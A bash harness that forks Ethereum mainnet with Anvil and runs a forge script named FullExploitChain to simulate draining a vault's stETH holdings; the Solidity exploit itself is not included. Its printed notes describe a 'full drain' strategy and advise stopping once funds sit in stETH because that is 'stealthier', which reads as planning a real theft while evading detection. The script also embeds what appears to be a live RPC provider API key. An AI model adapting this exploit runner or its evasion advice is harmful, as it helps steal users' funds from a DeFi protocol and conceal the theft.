#!/bin/bash

# Run FullExploitChain.s.sol on a local Anvil fork
# Usage: ./run_local_fork.sh [rpc_url] [block_number]
set -e

RPC_URL=${1:-${MAINNET_RPC_URL:-"https://eth-mainnet.g.alchemy.com/v2/ciDQECovJQpXvHppjWJrf"}}
BLOCK_NUMBER=${2:-"latest"}

# Create output directory
SCRIPT_NAME=$(basename "$0" .sh)
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
OUTPUT_DIR="test_results/${TIMESTAMP}_${SCRIPT_NAME}"
mkdir -p "$OUTPUT_DIR"

# Redirect all output to log file
LOG_FILE="$OUTPUT_DIR/test_output.log"
exec > >(tee "$LOG_FILE")
exec 2>&1

echo "=========================================="
echo "LOCAL FORK SIMULATION"
echo "=========================================="
echo "Configuration:"
echo "  RPC URL: $RPC_URL"
echo "  Block: $BLOCK_NUMBER"
echo "  Output Directory: $OUTPUT_DIR"
echo "=========================================="
echo ""

# Start Anvil fork in background, or reuse if already running and responsive
echo "Starting Anvil fork..."
ANVIL_PORT=8545
ANVIL_PID=$(lsof -ti:$ANVIL_PORT 2>/dev/null || echo "")

if [ ! -z "$ANVIL_PID" ]; then
    echo "Process found on port $ANVIL_PORT (PID: $ANVIL_PID)"
    if cast block-number --rpc-url "http://localhost:$ANVIL_PORT" > /dev/null 2>&1; then
        echo "Anvil is already running and responsive. Using existing instance."
        FORK_URL="http://localhost:$ANVIL_PORT"
        USE_EXISTING=true
    else
        echo "Process exists but Anvil is not responsive. Killing and starting fresh..."
        kill -9 $ANVIL_PID 2>/dev/null || true
        sleep 2
        ANVIL_PID=""
        USE_EXISTING=false
    fi
else
    USE_EXISTING=false
fi

if [ "$USE_EXISTING" != "true" ]; then
    if [ "$BLOCK_NUMBER" = "latest" ]; then
        anvil --fork-url "$RPC_URL" --port $ANVIL_PORT --host 0.0.0.0 --gas-limit 300000000 > /tmp/anvil.log 2>&1 &
    else
        anvil --fork-url "$RPC_URL" --fork-block-number "$BLOCK_NUMBER" --port $ANVIL_PORT --host 0.0.0.0 --gas-limit 300000000 > /tmp/anvil.log 2>&1 &
    fi

    ANVIL_PID=$!
    echo "Anvil started (PID: $ANVIL_PID)"
    echo "Waiting for Anvil to be ready..."
else
    echo "Using existing Anvil instance (PID: $ANVIL_PID)"
fi

for i in {1..30}; do
    if cast block-number --rpc-url "http://localhost:$ANVIL_PORT" > /dev/null 2>&1; then
        echo "Anvil is ready!"
        break
    fi
    if [ $i -eq 30 ]; then
        echo "Error: Anvil failed to start"
        kill $ANVIL_PID 2>/dev/null || true
        exit 1
    fi
    sleep 1
done

FORK_URL="http://localhost:$ANVIL_PORT"
echo "Fork URL: $FORK_URL"
echo ""

FORK_BLOCK=$(cast block-number --rpc-url "$FORK_URL" 2>/dev/null || echo "unknown")
echo "Fork block: $FORK_BLOCK"
echo ""

echo "=========================================="
echo "EXPLOIT SCRIPT EXECUTION"
echo "=========================================="
echo ""

# Set origin address (default: first Anvil account)
ORIGIN_ADDRESS=${ORIGIN_ADDRESS:-""}

if [ -z "$ORIGIN_ADDRESS" ]; then
    # Default Anvil account -- don't use cast wallet list (no --rpc-url supported by it!)
    ORIGIN_ADDRESS="0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"
fi

echo "ORIGIN CONFIGURATION:"
echo "  Address: $ORIGIN_ADDRESS"

ORIGIN_BALANCE=$(cast balance "$ORIGIN_ADDRESS" --rpc-url "$FORK_URL" 2>/dev/null || echo "0")
echo "  Initial Balance: $(cast --to-unit $ORIGIN_BALANCE ether 2>/dev/null || echo "unknown") ETH"
echo ""

cd "$(dirname "$0")"

echo "TEST MODE: MINIMAL BALANCE"
echo "  - Origin ETH: 0.01 ETH (minimal)"
echo "  - Vault stETH: 0.001 stETH (minimal)"
echo "  - Strategy: Query underlying vault balance for full drain"
echo "  - Uses targetDepositAmount (full vault balance) in deposit request"
echo ""
echo "SAFETY NOTE:"
echo "  Convert iETHv2 (istETH) to stETH and STOP."
echo "  Avoid further swaps - staying in stETH is stealthier."
echo ""
echo "=========================================="
echo "EXECUTING EXPLOIT SCRIPT"
echo "=========================================="
echo ""

# Run in simulation-only mode (no --broadcast) since vm.store cheatcodes don't work in broadcast
ORIGIN_ADDRESS="$ORIGIN_ADDRESS" forge script script/FullExploitChain.s.sol:FullExploitChain \
    --rpc-url "$FORK_URL" \
    --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 \
    -vvvv

# Save Anvil info to file
echo "$ANVIL_PID" > "$OUTPUT_DIR/anvil_pid.txt"
echo "$FORK_URL" > "$OUTPUT_DIR/fork_url.txt"
echo "$FORK_BLOCK" > "$OUTPUT_DIR/fork_block.txt"

echo ""

echo "=========================================="

echo ""
echo "=========================================="
echo "EXPLOIT SIMULATION COMPLETE"
echo "=========================================="
echo ""
echo "OUTPUT FILES:"
echo "  Directory: $OUTPUT_DIR"
echo "  - test_output.log (full execution log with all console output)"
echo "  - anvil_pid.txt (Anvil process ID)"
echo "  - fork_url.txt (Fork RPC URL)"
echo "  - fork_block.txt (Fork block number)"
echo ""
echo "ANVIL STATUS:"
echo "  - Running on port: $ANVIL_PORT"
echo "  - Process ID: $ANVIL_PID"
echo "  - Fork URL: $FORK_URL"
echo "  - Fork block: $FORK_BLOCK"
echo ""
echo "TO STOP ANVIL:"
echo "  kill $ANVIL_PID"
echo "  OR: pkill -f '''anvil.*fork'''"
echo ""
echo "TO INTERACT WITH FORK:"
echo "  cast send ... --rpc-url $FORK_URL"
echo "  cast call ... --rpc-url $FORK_URL"
echo ""
echo "=========================================="
echo "Check test_output.log for detailed results"
echo "Look for 'FINAL ORIGIN STETH BALANCE' at the end"
echo "=========================================="

